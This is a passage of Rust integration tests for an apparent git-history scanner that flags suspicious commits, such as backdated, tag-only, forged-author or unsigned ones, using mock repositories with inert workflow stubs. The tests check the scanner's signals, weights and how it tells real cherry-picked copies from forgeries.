        assert!(value.contains(counts), "{what}: {value}");
        assert!(
            (sensitive[0]["weight"].as_f64().unwrap() - weight).abs() < 1e-9,
            "{what}: {}",
            sensitive[0]
        );
    }
}

/// A project in its first month has no usual editors of anything. Whoever
/// adds its first workflow is setting it up, and everyone in it is a founder.
#[test]
fn the_first_workflow_of_a_week_old_project_gets_no_bonus() {
    let mut repo = TestRepo::new("young-project");
    repo.write("src/lib/l.txt", "lib\n");
    repo.commit(BOB, "Initial project layout for the library module");
    for i in 1..=5usize {
        repo.append_lines("src/lib/l.txt", &format!("lib {i}"), i + 2);
        repo.commit(
            BOB,
            &format!("Extend library module with helper number {i}"),
        );
    }

    // Day 6: an identity nobody has seen adds the first workflow.
    repo.write(".github/workflows/sysdiag.yml", "name: sysdiag\non: push\n");
    let planted = repo.commit(FRANK, "Update the build configuration for diagnostics");

    let all = repo.scan_all(&[]);
    let found = commit_in(&all, &planted, "first workflow of a young project");
    assert_eq!(
        signal_types(found),
        vec!["sensitive_path"],
        "signals: {}",
        found["signals"]
    );
    let sensitive = signals_of(found, "sensitive_path")[0];
    let sensitive_value = sensitive["value"].as_str().unwrap();
    assert!(
        sensitive_value.contains("category=ci_cd prior_edits=0 repo_prior_edits=0"),
        "{sensitive_value}"
    );
    assert!((sensitive["weight"].as_f64().unwrap() - 1.0).abs() < 1e-9);

    let (report, _) = repo.scan(&[]);
    assert!(
        find_commit(&report, &planted).is_none(),
        "one signal at 1.0 is not reported"
    );
}

#[test]
fn a_commit_dated_before_its_parent_stands_out() {
    let mut repo = established_project("backdated");
    let tip_day = repo.day - 1;

    // Dated 20 days before the commit it sits on.
    repo.append_lines("src/lib/l.txt", "backdated", 2);
    let backdated = repo.commit_on_day(
        BOB,
        BOB,
        "Extend library module with helper number 41",
        &[],
        tip_day - 20,
    );

    // The next commit carries today's date again, so it is after its parent.
    repo.append_lines("src/lib/l.txt", "today", 2);
    let normal = repo.commit(BOB, "Extend library module with helper number 42");

    let all = repo.scan_all(&[]);

    let flagged = commit_in(&all, &backdated, "backdated commit");
    let signals = signals_of(flagged, "commit_older_than_parent");
    assert_eq!(signals.len(), 1, "signals: {}", flagged["signals"]);
    assert_eq!(signals[0]["value"], "days_before_parent=20.0");
    assert!((signals[0]["weight"].as_f64().unwrap() - 1.5).abs() < 1e-9);
    assert_eq!(flagged["signal_kinds"], serde_json::json!(["dates"]));

    let normal = commit_in(&all, &normal, "commit after the backdated one");
    assert!(signals_of(normal, "commit_older_than_parent").is_empty());

    let flagged_count = all["suspicious"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|commit| !signals_of(commit, "commit_older_than_parent").is_empty())
        .count();
    assert_eq!(
        flagged_count, 1,
        "only the backdated commit is out of order"
    );
}

#[test]
fn a_tag_on_no_branch_stands_out() {
    let mut repo = established_project("tags");
    let on_branch = repo.git(&["rev-parse", "HEAD"]);
    repo.git(&["tag", "v1.0.0"]);

    // A commit made off to the side, reachable only through its tags.
    repo.git(&["checkout", "-q", "--detach"]);
    repo.append_lines("src/lib/l.txt", "side", 2);
    let off_branch = repo.commit(BOB, "Extend library module with helper number 41");
    repo.git(&["tag", "v1.0.1"]);
    repo.git(&["tag", "-a", "-m", "release", "v1"]);
    repo.git(&["checkout", "-q", "main"]);

    // Scanning from HEAD never reaches it.
    let head_only = repo.scan_all(&[]);
    assert!(find_commit(&head_only, &off_branch).is_none());

    let all = repo.scan_all(&["--all-branches"]);
    let flagged = commit_in(&all, &off_branch, "commit only tags reach");
    let signals = signals_of(flagged, "tag_only_commit");
    assert_eq!(signals.len(), 1, "signals: {}", flagged["signals"]);
    assert_eq!(signals[0]["value"], "tags=[v1, v1.0.1]");
    assert_eq!(flagged["signal_kinds"], serde_json::json!(["refs"]));

    let tagged_on_branch = commit_in(&all, &on_branch, "tagged commit on main");
    assert!(
        signals_of(tagged_on_branch, "tag_only_commit").is_empty(),
        "a tag on a branch commit is the normal case"
    );
}

#[test]
fn cherry_picked_copies_are_scored_once() {
    let mut repo = established_project("copies");
    repo.git(&["branch", "release"]);

    // A change on main, in a file the release branch does not have yet.
    repo.append_lines("src/lib/parser.txt", "parser", 6);
    let original = repo.commit(BOB, "Fix the parser in the library module");
    let original_day = repo.day - 1;

    // Thirty days later Carol cherry-picks it onto the release branch.
    repo.git(&["checkout", "-q", "release"]);
    let copy = repo.cherry_pick(&original, CAROL, original_day + 30);

    // A forgery reuses the change's author, date and subject, but adds a
    // workflow file. It is not the same change and must not pass as a copy.
    repo.append_lines("src/lib/parser.txt", "parser", 6);
    repo.write(".github/workflows/release.yml", "on: push\njobs: {}\n");
    repo.git(&["add", "-A"]);
    let author_date = format!("{} +0000", BASE_TIME + original_day * 86_400);
    let committer_date = format!("{} +0000", BASE_TIME + (original_day + 31) * 86_400);
    let output = repo
        .git_command()
        .args(["commit", "-q", "-m", "Fix the parser in the library module"])
        .env("GIT_AUTHOR_NAME", BOB.name)
        .env("GIT_AUTHOR_EMAIL", BOB.email)
        .env("GIT_AUTHOR_DATE", &author_date)
        .env("GIT_COMMITTER_NAME", CAROL.name)
        .env("GIT_COMMITTER_EMAIL", CAROL.email)
        .env("GIT_COMMITTER_DATE", &committer_date)
        .output()
        .expect("run git commit");
    assert!(output.status.success());
    let forgery = repo.git(&["rev-parse", "HEAD"]);
    repo.git(&["checkout", "-q", "main"]);

    // Kept apart, the copy is read as a commit of its own: a different
    // committer, a month after it was written.
    let kept = repo.scan_all(&["--all-branches", "--keep-copies"]);
    assert_eq!(kept["scan"]["collapse_copies"], false);
    assert_eq!(kept["stats"]["copy_commits"], 0);
    let kept_copy = commit_in(&kept, &copy, "cherry-pick, copies kept");
    assert_eq!(signals_of(kept_copy, "author_committer_mismatch").len(), 1);
    assert_eq!(signals_of(kept_copy, "author_committer_time_gap").len(), 1);

    // Collapsed, the change is scored where it is oldest.
    let all = repo.scan_all(&["--all-branches"]);
    assert_eq!(all["scan"]["collapse_copies"], true);
    assert_eq!(all["stats"]["copy_commits"], 1);
    assert_eq!(
        all["stats"]["scanned_commits"],
        kept["stats"]["scanned_commits"]
    );

    let collapsed_copy = commit_in(&all, &copy, "cherry-pick, copies collapsed");
    assert_eq!(collapsed_copy["copy_of"], original.as_str());
    assert!(
        collapsed_copy["signals"].as_array().unwrap().is_empty(),
        "a cherry-pick's committer and date are not evidence: {}",
        collapsed_copy["signals"]
    );
    let scored_original = commit_in(&all, &original, "original of the cherry-pick");
    assert_eq!(
        scored_original["copies"],
        serde_json::json!([copy.as_str()])
    );
    assert!(scored_original.get("copy_of").is_none());

    let forged = commit_in(&all, &forgery, "forgery reusing the change's metadata");
    assert!(
        forged.get("copy_of").is_none(),
        "different files, so not a copy"
    );
    assert!(!signals_of(forged, "author_committer_mismatch").is_empty());
    assert!(!signals_of(forged, "author_committer_time_gap").is_empty());
    assert!(!signals_of(forged, "sensitive_path").is_empty());

    // Without --all-branches nothing is collapsed.
    let head_only = repo.scan_all(&[]);
    assert_eq!(head_only["scan"]["collapse_copies"], false);
}

/// A commit can be given the author, author date, subject, files and line
/// counts of a real one: whoever forges it chooses all of them. With
/// `--all-branches` that must not let it pass as a cherry-picked copy, which
/// is scored on almost nothing.
#[test]
fn a_forgery_with_the_line_counts_of_a_real_commit_is_not_a_copy() {
    let mut repo = established_project("lookalike");
    repo.write(".github/workflows/ci.yml", "name: ci\non: push\n");
    repo.commit(
        BOB,
        "Add the continuous integration workflow for the library",
    );
    repo.git(&["branch", "side"]);
    repo.git(&["branch", "release"]);

    // Two real changes by Bob: two lines in the workflow, and a binary file.
    repo.append_lines(".github/workflows/ci.yml", "step", 2);
    let original = repo.commit(BOB, "Run the library tests in the integration workflow");
    let original_day = repo.day - 1;
    repo.write("assets/logo.bin", "\0\u{1}\u{2}logo, first version\0");
    let logo = repo.commit(BOB, "Add the project logo to the assets directory");
    let logo_day = repo.day - 1;

    // On a side branch, sixty days later, Frank, who has no commits here,
    // commits under Bob's name, dates and subjects: two other lines in the
    // same workflow, and other bytes in the same binary file.
    repo.git(&["checkout", "-q", "side"]);
    repo.append_lines(".github/workflows/ci.yml", "fetch", 2);
    let forgery = repo.commit_dated(
        BOB,
        original_day,
        FRANK,
        original_day + 60,
        "Run the library tests in the integration workflow",
        &[],
    );
    repo.write("assets/logo.bin", "\0\u{1}\u{2}logo, other bytes\0\0");
    let forged_logo = repo.commit_dated(
        BOB,
        logo_day,
        FRANK,
        logo_day + 60,
        "Add the project logo to the assets directory",
        &[],
    );

    // Real cherry-picks of both changes, for contrast.
    repo.git(&["checkout", "-q", "release"]);
    let pick = repo.cherry_pick(&original, CAROL, original_day + 30);
    let logo_pick = repo.cherry_pick(&logo, CAROL, logo_day + 30);
    repo.git(&["checkout", "-q", "main"]);

    let kept = repo.scan_all(&["--all-branches", "--keep-copies"]);
    let all = repo.scan_all(&["--all-branches"]);

    // The real cherry-picks are copies, each of its own original.
    assert_eq!(all["stats"]["copy_commits"], 2);
    assert_eq!(
        commit_in(&all, &pick, "cherry-pick of the workflow change")["copy_of"],
        original.as_str()
    );
    assert_eq!(
        commit_in(&all, &logo_pick, "cherry-pick of the binary file")["copy_of"],
        logo.as_str()
    );
    assert_eq!(
        commit_in(&all, &original, "workflow change")["copies"],
        serde_json::json!([pick.as_str()])
    );
    assert_eq!(
        commit_in(&all, &logo, "binary file")["copies"],
        serde_json::json!([logo_pick.as_str()])
    );

    // The forgeries are not: they carry every signal they carry when copies
    // are not collapsed at all.
    for (sha, what) in [
        (&forgery, "forged workflow change"),
        (&forged_logo, "forged binary file"),
    ] {
        let forged = commit_in(&all, sha, what);
        assert!(forged.get("copy_of").is_none(), "{what} passed as a copy");
        assert!(
            !signals_of(forged, "author_committer_mismatch").is_empty(),
            "{what}"
        );
        assert!(
            !signals_of(forged, "author_committer_time_gap").is_empty(),
            "{what}"
        );
        assert_eq!(
            signal_types(forged),
            signal_types(commit_in(&kept, sha, what)),
            "{what}: collapsing copies changed which signals fire"
        );
    }
    let forged = commit_in(&all, &forgery, "forged workflow change");
    assert!(!signals_of(forged, "sensitive_path").is_empty());

    // And the forged workflow change is in the default report.
    let (report, _) = repo.scan(&["--all-branches"]);
    let reported = commit_in(
        &report,
        &forgery,
        "forged workflow change, default settings",
    );
    assert!(reported["score"].as_f64().unwrap() >= 3.0);
    assert!(kinds_of(reported).len() >= 2);
}

/// `--min-signal-kinds 2` is the default. A scan limited to signals of one
/// kind cannot meet it, and must not come back empty for that reason.
#[test]
fn a_scan_limited_to_one_kind_of_signal_still_reports() {
    let mut repo = established_project("one-kind");
    repo.write(".github/workflows/ci.yml", "name: ci\non: push\n");
    repo.commit(
        BOB,
        "Add the continuous integration workflow for the library",
    );
    repo.write(".github/workflows/sysdiag.yml", "name: sysdiag\non: push\n");
    let planted = repo.commit(FRANK, "Update the build configuration for diagnostics");

    let (report, stderr) = repo.scan(&["--enable-signal", "sensitive_path", "--threshold", "1"]);
    assert_eq!(report["scan"]["min_signal_kinds"], 1);
    assert!(
        stderr.contains("kind(s) of evidence"),
        "the lowered requirement should be announced: {stderr}"
    );
    let found = commit_in(&report, &planted, "workflow commit, one signal enabled");
    assert_eq!(signal_types(found), vec!["sensitive_path"]);
    assert_eq!(report["stats"]["held_back_count"], 0);

    // With every signal active nothing is lowered and nothing is announced.
    let (full, stderr) = repo.scan(&[]);
    assert_eq!(full["scan"]["min_signal_kinds"], 2);
    assert!(!stderr.contains("kind(s) of evidence"), "{stderr}");

    // A requirement the active signals can meet is left alone.
    let (two, stderr) = repo.scan(&[
        "--enable-signal",
        "sensitive_path",
        "--enable-signal",
        "new_author",
        "--threshold",
        "1",
    ]);
    assert_eq!(two["scan"]["min_signal_kinds"], 2);
    assert!(!stderr.contains("kind(s) of evidence"), "{stderr}");
    assert_eq!(
        kinds_of(commit_in(
            &two,
            &planted,
            "workflow commit, two signals enabled"
        )),
        vec!["target", "tenure"]
    );
}

/// With `--since` the scan sees only the window, so an author who was quiet
/// until then would look as if they had just arrived. The new-author signal
/// does not run in that case, and says so.
#[test]
fn a_date_window_does_not_make_a_returning_author_look_new() {
    let mut repo = established_project("window");

    // Carol's first commit is on day 41.
    repo.append_lines("src/lib/l.txt", "carol", 3);
    repo.commit(CAROL, "Fix a typo in the library module helper text");

    // Sixty days later Bob is still at work.
    repo.day = 101;
    for i in 0..3usize {
        repo.append_lines("src/lib/l.txt", &format!("later {i}"), 4);
        repo.commit(BOB, &format!("Extend library module with later helper {i}"));
    }

    // On day 140 Carol comes back and edits the dependency file.
    repo.day = 140;
    repo.append_lines("package.json", "flatmap", 1);
    let edit = repo.commit(CAROL, "Add the flat map helper to the dependency list");

    // Over the whole history she has been around for 99 days.
    let all = repo.scan_all(&[]);
    let whole = commit_in(&all, &edit, "returning author's edit, whole history");
    let sensitive = signals_of(whole, "sensitive_path");
    assert_eq!(sensitive.len(), 1, "signals: {}", whole["signals"]);
    assert!((sensitive[0]["weight"].as_f64().unwrap() - 1.5).abs() < 1e-9);
    assert!(
        signals_of(whole, "new_author").is_empty(),
        "{}",
        whole["signals"]
    );

    // A window that starts on day 59 holds only her second commit.
    let (windowed, stderr) = repo.scan(&[
        "--since",
        "2025-03-01",
        "--threshold",
        "0",
        "--top",
        "100000",
    ]);
    assert_eq!(windowed["stats"]["scanned_commits"], 4);
    let inside = commit_in(&windowed, &edit, "returning author's edit, inside a window");
    // Hers is the first edit to the dependency file inside the window, 39
    // days after the window's first commit. The window cannot show whether
    // anyone edited the file before it, so that is not a first edit and
    // carries no bonus.
    let sensitive = signals_of(inside, "sensitive_path");
    assert_eq!(sensitive.len(), 1, "signals: {}", inside["signals"]);
    let sensitive_value = sensitive[0]["value"].as_str().unwrap();
    assert!(
        sensitive_value.contains("category=dependency prior_edits=0 repo_prior_edits=0"),
        "{sensitive_value}"
    );
    assert!((sensitive[0]["weight"].as_f64().unwrap() - 0.5).abs() < 1e-9);
    assert!(
        signals_of(inside, "new_author").is_empty(),
        "{}",
        inside["signals"]
    );
    assert!(
        stderr.contains("new_author does not run with --since"),
        "the switched-off signal should be announced: {stderr}"
    );
}

/// A commit pushed in someone else's name: the author always signs, this
/// commit has no signature, and its committer has never appeared here. It is
/// small and ordinary otherwise. Who committed it and whether it is signed
/// are two kinds of evidence, so it is reported.
#[test]
fn an_unsigned_commit_in_a_signers_name_by_an_unknown_committer_is_reported() {
    let mut repo = TestRepo::new("unsigned-handoff");
    let key_dir = repo.dir.with_extension("keys");
    let _ = fs::remove_dir_all(&key_dir);
    fs::create_dir_all(&key_dir).unwrap();

    let Some((key, _)) = generate_ssh_key(&key_dir) else {
        eprintln!("skipping: ssh-keygen is not available to create a signing key");
        let _ = fs::remove_dir_all(&key_dir);
        return;
    };
    let signing = [
        "gpg.format=ssh".to_string(),
        format!("user.signingkey={}", key.display()),
        "commit.gpgsign=true".to_string(),
    ];
    let signing: Vec<&str> = signing.iter().map(String::as_str).collect();

    for i in 1..=30usize {
        repo.append_lines("src/lib/l.txt", &format!("lib {i}"), (i * 5 % 17) + 1);
        repo.commit_with(
            BOB,
            BOB,
            &format!("Extend library module with helper number {i}"),
            &signing,
        );
    }
    repo.append_lines("src/lib/l.txt", "plain", 4);
    let planted = repo.commit_with(
        BOB,
        FRANK,
        "Extend library module with helper number 31",
        &[],
    );

    let (report, _) = repo.scan(&[]);
    let _ = fs::remove_dir_all(&key_dir);

    let found = commit_in(&report, &planted, "unsigned commit by an unknown committer");
    assert_eq!(
        signal_types(found),
        vec!["author_committer_mismatch", "unsigned_commit_anomaly"],
        "signals: {}",
        found["signals"]
    );
    assert_eq!(kinds_of(found), vec!["identity", "signing"]);
    assert!(found["score"].as_f64().unwrap() >= 3.0);
}
